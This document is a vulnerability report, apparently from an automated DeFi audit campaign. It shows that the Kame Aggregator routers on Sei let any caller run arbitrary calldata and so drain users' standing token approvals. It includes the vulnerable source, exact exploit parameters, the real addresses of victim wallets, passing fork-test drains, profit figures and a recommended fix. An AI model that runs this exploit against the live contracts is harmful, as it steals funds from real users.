# Kame Aggregator — arbitrary executor call drains standing user approvals

- **Campaign:** `remaining-defi-categories` (Phase 6, Wave 31, Agent 8)
- **Target:** Kame Aggregator (`kame-aggregator`, queue rank 1514, DEX Aggregator / `aggregators`)
- **Chain:** Sei (chain ID 1329)
- **Verdict:** **EXTRACTABLE — HIGH** (proven on deployed bytecode; residual extractable value at pinned block is small, ~$0.06)
- **PoC:** `research/campaigns/remaining-defi-categories/waves/wave_31/work/kame-aggregator/fuzz/test/KameFork.t.sol`
- **Pinned block:** Sei `251195029` (timestamp `1798404344`, 2026-12-27 20:45:44 UTC)
- **CI evidence:** GitHub Actions run `52174033068` (`poc3`), artifacts in `research/campaigns/remaining-defi-categories/waves/wave_31/work/kame-aggregator/ci-artifacts/run-52174033068/`

## 1. Deployment and discovery summary

DefiLlama lists Kame Aggregator on Sei only (`chains: ["Sei"]`, `module: dummy.js`, URL `https://kame.ag/`). Full discovery (frontend bundle, docs, explorer, tx trace, CREATE2 derivation) found **11 contracts on Sei chain 1329, all created by one deployer EOA `0x7d20935cd55dc77a3b2a875079cb02a0b4dd04a7` through the Arachnid CREATE2 proxy `0x4e59b44847b379578588920ca78fbf26c0b4956c`**:

| Role | Address | Runtime size | Runtime keccak | Creation block / tx |
|---|---|---:|---|---|
| AggregationRouter **v1** | `0x1415E8eeC45DAE07E7bBdf57A88ea0a309233617` | 2,111 B | `0x228d517509b38eff4ddb0a82fa8365ef182b71119b43a0d1a70d8cedb93d514d` | 153007439 / `0x6945e275…207c8a` |
| AggregationRouter **v2** | `0x14bb98581Ac1F1a43fD148db7d7D793308Dc4d80` | 2,097 B | `0x39f393386fe428a7ffbe810ec515a563300bd085d0e32fe53d0653840990900a` | 155226564 / `0xf6e27994…e9b55c` |
| AggregationRouter v2 alt metadata | `0x9B3Efd04E573cC674AaDb32679d6cCeE24502917` | 2,097 B | `0xa55b11e2fea5aa0911c2b21b3711076fd414a7c12405ce0cdc9725813f0c2590` | 157420070 / `0x183b943f…2e602d` |
| Executors (8) | `0x508e…6680`, `0xaa98…0ff2`, `0xca5c…4f37`, `0xaf49…9857`, `0x2ea4…aeb2`, `0xe8bf…dfa`, `0xe162…fd58`, `0x9C26…` | 10,128–15,214 B | five clusters | 153007753–157708823 |

The live frontend bundle `_app-8da00674402bf845.js` contains the router array
`["0x1415E8eeC45DAE07E7bBdf57A88ea0a309233617", "0x14bb98581Ac1F1a43fD148db7d7D793308Dc4d80"]` and uses
`0x14bb9858…` as the default router. The docs (`https://docs.kame.ag`) describe the approval model explicitly:
*"Give permission for Kame Contract, you can trade through any DEX without need to grant access for each DEX."*

Both router v1 and v2 have verified Etherscan V2 source at chain 1329 (solc 0.8.26, optimizer 200 runs). The alt v2 router bytecode differs from `0x14bb…` only in the final 32 metadata-hash bytes (offsets 2054–2085), so its logic is the same.

## 2. Root cause

Verified `AggregationRouter` source (v2 at `0x14bb…`; v1 at `0x1415…` has the same core call plus `minReturnAmount`):

```solidity
function swap(SwapParams calldata params) external payable returns (uint256 returnAmount) {
    IERC20 srcToken = params.srcToken;
    if (srcToken.isETH() && msg.value != params.amount) revert InvalidMsgValue();

    if (!srcToken.isETH()) srcToken.safeTransferFrom(msg.sender, params.executor, params.amount);

    (bool success, bytes memory returnData) = params.executor.call{value: msg.value}(params.executeParams);
    if (!success) revert ExecuteFailed();

    returnAmount = abi.decode(returnData, (uint256));

    emit Swapped(address(params.srcToken), address(params.dstToken), params.amount, returnAmount, params.extraData);
}
```

- **`params.executor` is fully caller-supplied and never allow-listed.**
- **`params.executeParams` is arbitrary calldata executed by the router.**
- Because the router holds users' standing ERC-20 approvals (the documented "approve Kame Contract once" UX), the
  router can be made to call any approved token's `transferFrom(victim, attacker, amount)` **with the router as
  `msg.sender`**, spending the victim's allowance.
- The source-token guard does not help: the attacker passes `srcToken = address(0)` (the `isETH()` sentinel) with
  `amount = 0` and `msg.value = 0`, so no transfer is pulled from the attacker. The call then goes straight to
  `executor = token`.
- In v1, `minReturnAmount` is also satisfied trivially: an ERC-20 `transferFrom` returns `bool true`, which ABI-decodes
  to `uint256 1`; passing `minReturnAmount = 1` passes the check.
- In v2 the `minReturnAmount` check is absent; the attacker need not even care about the return value.

The executors are not required at all: the attacker replaces the legitimate executor with the token contract itself.
The router's owner is the Arachnid CREATE2 deployer (`0x4e59b44847b379578588920ca78fbf26c0b4956c`), so
`rescueFunds` is locked; this does not protect user approvals and does not prevent the public `swap()` path.

## 3. Exploit path (one transaction per victim token)

1. Attacker calls `AggregationRouter v1.swap` with:
   - `srcToken = address(0)` (ETH sentinel), `dstToken = address(0)`
   - `amount = 0`, `msg.value = 0`, `minReturnAmount = 1`
   - `executor = token` (e.g. WETH or WSEI)
   - `executeParams = abi.encodeWithSelector(IERC20.transferFrom.selector, victim, attacker, victimBalance)`
2. Router skips `safeTransferFrom` (srcToken is the ETH sentinel), then executes
   `token.call(abi.encodeCall(transferFrom, (victim, attacker, amount)))`.
3. At the token, `msg.sender` is the router, which has the victim's infinite allowance → transfer succeeds.
4. Router decodes the token's `bool true` return as `returnAmount = 1`, emits `Swapped`, and returns.
5. For v2 `0x14bb…` the same path works without `minReturnAmount`; the pinned-block proof uses a model victim on
   v2 because no residual on-chain victim held a v2 allowance at the pin (the model victim proves the deployed v2
   router accepts the arbitrary executor call).

No privileged role, signature, user interaction, flash loan, or capital is required. The exploit is a single
unprivileged call per token.

## 4. Before / after state at pinned block (Sei `251195029`)

Residual victims holding infinite allowance to router **v1** (`0x1415…`) at the pinned block (verified at pin and
re-checked at latest block `251202094`; unchanged):

| Token | Victim | Balance before (wei) | Allowance → v1 | After PoC (wei) | Attacker gain | Gas used |
|---|---|---:|---|---:|---:|---:|
| WETH (`0x160345…42d8`, 18d) | `0x8C18A9678db391A7b7471E4132aF515e0feDd2Be` | `30913128401775` (0.000030913128401775) | `type(uint256).max` | 0 | `30913128401775` WETH | 66,824 |
| YAKA (`0x51121B…444b`, 18d) | `0x8e4379D9B5E4c7441499272BFe8E7583026151E0` | `1111958745784902` (0.001111958745784902) | `type(uint256).max` | 0 | `1111958745784902` YAKA | 64,150 |
| WSEI (`0xE30feD…e8C7`, 18d) | `0x54df41b62558C1bC5C33ad222ad008E4564c06a9` | `1416377925` (1.416377925e-9) | `type(uint256).max` | 0 | `1416377925` WSEI | 63,979 |
| WSEI (`0xE30feD…e8C7`, 18d) | `0xf15d03D02aC4a5c8944435416587FF3a4c9c5ea1` | `355495486219025542` (0.355495486219025542) | `type(uint256).max` | 0 | `355495486219025542` WSEI | 46,927 |

Total WSEI = `355496902596817467` wei (0.355496902596817467 WSEI).

CI run `52174033068` (deployed-code fork, block 251195029) output:

```text
[PASS] testFuzz_v1_arbitraryAmountDrain(uint256) (runs: 1000, μ: 93676, ~: 94217)
[PASS] testFuzz_v2_arbitraryAmountDrain(uint256) (runs: 1000, μ: 92295, ~: 92299)
[PASS] test_poc_drainResidualVictims() (gas: 332100)
Logs:
  gas WETH via v1: 66824
  gas YAKA via v1: 64150
  gas WSEI_A via v1: 63979
  gas WSEI_B via v1: 46927
  gas WSEI synthetic via v2: 49236
[PASS] test_state_pin_deployedCodeAndLockedNative() (gas: 71201)
Suite result: ok. 4 passed; 0 failed; 0 skipped
```

The `test_state_pin_deployedCodeAndLockedNative` test also verifies:
- router v2 native balance `12,395,875,736,223,585,727` wei is **not** drainable through `swap` (it forwards only
  `msg.value`; `rescueFunds` is `onlyOwner` and owner is the Arachnid CREATE2 deployer).
- all four residual victim allowances/balances are live at the pin.

Additional residual surface (not asserted in the PoC): two MILLI (`0x95597E…dBE1`, 6d) holders
`0x5daBC0…5F0d1` (balance 38.195261 MILLI) and `0x6A250f…739` (balance 8244.215043 MILLI) still hold non-zero
allowances to v1 (and `0x5daBC0…` also to v2). MILLI's token logic touches Sei precompile `0x1004`, which the local
Foundry EVM cannot emulate; the first CI attempt (`run-52173817324`) reverted on that token. The same arbitrary
executor path should apply on Sei if MILLI is a standard spendable ERC-20; this remains unverified in the local fork.

## 5. Economics

Prices used: WETH ≈ `$1,582.45` (CoinGecko), WSEI ≈ `$0.03004822` (GeckoTerminal Wrapped SEI), YAKA ≈
`$0.0000009646` (GeckoTerminal, negligible).

- WETH: `0.000030913128401775 × $1,582.45 ≈ $0.048918`
- YAKA: `0.001111958745784902 × $0.0000009646 ≈ $0.000000001`
- WSEI total: `0.355496902596817467 × $0.03004822 ≈ $0.010682`
- **Gross extracted ≈ $0.0596**
- Total gas for four real-victim drains: `241,880` gas. At pin gas price `55 gwei` (`241,880 × 55e9 wei`),
  gas cost = `0.0133034 SEI ≈ $0.00040`.
- **Net positive ≈ +$0.0592**, no capital lockup, no flash loan, no slippage.

The on-chain residual extractable value at the pin is very small, but the vulnerability is real and reproducible
against the deployed verified contracts; any user who has granted an infinite approval to v1 or v2 (including the
current default router v2) is exposed to full-balance theft. The 12.3959 SEI (≈$0.37 at SEI $0.03) sitting in router v2
is not reachable through this path.

## 6. Reproduction

- Fork test (Foundry): `research/campaigns/remaining-defi-categories/waves/wave_31/work/kame-aggregator/fuzz/test/KameFork.t.sol`
  - Pin: `vm.createSelectFork(..., 251195029)`
  - Run: `cd <workdir>/fuzz && forge test --fuzz-runs 1000 -vv`
  - Key tests: `test_poc_drainResidualVictims`, `testFuzz_v1_arbitraryAmountDrain`,
    `testFuzz_v2_arbitraryAmountDrain`, `test_state_pin_deployedCodeAndLockedNative`.
- CI: `bash ci/ci_heavy.sh --wave 31 --slug kame-aggregator --job poc3 --timeout 45 --command 'mkdir -p ci-output && cd fuzz && forge test --fuzz-runs 1000 -vv | tee ci-output/kame_poc.log'`
  - Successful run ID `52174033068`, log `work/kame-aggregator/ci-artifacts/run-52174033068/…/ci-output/kame_poc.log`.
- Evidence bundle: `work/kame-aggregator/evidence/deployment.json`, `work/kame-aggregator/raw/` (verified source and
  executor decompile), `addresses/kame-aggregator.json` (full deployment/lineage).

## 7. Risk / impact and fix

- **Impact:** full theft of any ERC-20 balance for which a user has approved Kame router v1/v2 (standing infinite
  approvals are the documented integration flow). At the pinned block the remaining balances are small; historical
  approvals may include many wallets, and current users approving v2 remain at risk.
- **Fix:** remove caller-supplied `executor` from `swap()` or restrict it to an owner-managed allowlist of audited
  executor code hashes; never pass arbitrary `executeParams` to a caller-supplied target; bind the swap
  `msg.sender`/payer in the executor; validate `returnData.length == 32` for v1; consider one-time/exact approvals
  and sweep/revoke legacy router approvals. Migrate users off v1/v2 to a patched router.
